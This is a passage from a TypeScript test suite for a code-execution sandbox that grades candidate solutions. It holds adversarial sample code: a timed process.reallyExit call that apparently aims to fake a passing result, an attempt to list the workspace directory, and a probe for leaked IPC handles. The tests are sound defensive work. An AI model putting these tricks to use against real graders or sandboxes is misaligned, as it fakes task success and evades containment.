setTimeout(() => (process as any).reallyExit?.(0), 200);
await new Promise((r) => setTimeout(r, 1000));
export function solve(x: number) { return -1; }
`;
    const r = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: { "src/sol.ts": candidate },
      testCode: `import { solve } from "./src/sol"; test("hidden", () => { if (solve(2) !== 4) throw new Error("wrong"); });`,
      timeoutMs: 8000,
    });
    expect(r.passed).toBe(false);
    expect(r.tests.some((t) => t.passed)).toBe(false);
  }, 20000);

  it("R-2: TS/JS candidate code cannot readdir workspace root via per-file --allow-fs-read scoping", async () => {
    const r = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: {
        "src/sol.ts": `
import fs from "node:fs";
export function solve() {
  try {
    return fs.readdirSync(process.cwd()).length;
  } catch {
    return -1;
  }
}
`,
      },
      testCode: `import { solve } from "./src/sol"; test("cannot readdir workspace", () => { if (solve() !== -1) throw new Error("Directory listing should be denied"); });`,
      timeoutMs: 8000,
    });
    expect(r.passed).toBe(true);
  }, 20000);

  it("R-2: runner.mjs never stores ipcNonce on disk and hides process.channel from candidate code", async () => {
    const fs = await import("node:fs");
    const os = await import("node:os");
    const path = await import("node:path");
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "ipc-disk-check-"));
    try {
      const secretNonce = "deadbeefcafebabe1234567890abcdef";
      const prep = prepareJsTsHarnessWorkspace({
        tmpDir,
        request: {
          language: "typescript",
          code: "export const x = 1;",
          testCode: 'test("t", () => {});',
          timeoutMs: 5000,
          memoryLimitMb: 64,
        },
        materializedRelFiles: [],
        language: "typescript",
        markers: {
          resultsStartMarker: "S",
          resultsEndMarker: "E",
          ipcNonce: secretNonce,
        },
      });
      expect(prep.ok).toBe(true);
      if (prep.ok) {
        const diskScript = fs.readFileSync(prep.entryMjsPath, "utf8");
        expect(diskScript).not.toContain(secretNonce);
      }
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }

    const r = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: {
        "src/sol.ts": `
export function checkChannel(): boolean {
  return (process as any).channel === undefined && (process as any).send === undefined;
}
`,
      },
      testCode: `import { checkChannel } from "./src/sol"; test("process.channel and process.send are undefined", () => { if (!checkChannel()) throw new Error("IPC handles leaked"); });`,
      timeoutMs: 8000,
    });
    expect(r.passed).toBe(true);
  }, 20000);
});

